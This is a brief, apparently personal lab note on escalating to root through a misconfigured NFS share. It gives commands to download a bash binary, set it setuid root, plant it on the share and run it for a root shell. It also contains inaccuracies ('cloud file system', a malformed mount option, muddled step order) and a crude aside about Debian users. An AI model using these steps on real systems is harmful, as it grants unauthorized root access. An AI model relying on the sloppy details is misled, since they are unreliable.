#web 
# Information

stands for network file system, it is basically a cloud file system which you can mount to your pc and can modify the system phisycally if it is configured wrong. you will need the nfs-common package if you are using debian and you are gay, else you will need the nfs package

# Exploitation

cd ~/Downloads/ && wget https://github.com/polo-sec/writing/raw/master/Security%20Challenge%20Walkthroughs/Networks%202/bash
sudo chown root bash && sudo chmod +s bash 
''' then make sure you have the -rwsr-sr-x permission on the file '''
cp ~/Downloads/bash /mnt/nfs_sys/
''' connect, then run the following command to get the root bash"'
./bash -p
# Connecting

before we connect, scan it using the -A and -p- flags
sudo mount -t nfs <ip>:share (or any other groupname) /mnt/ -nolock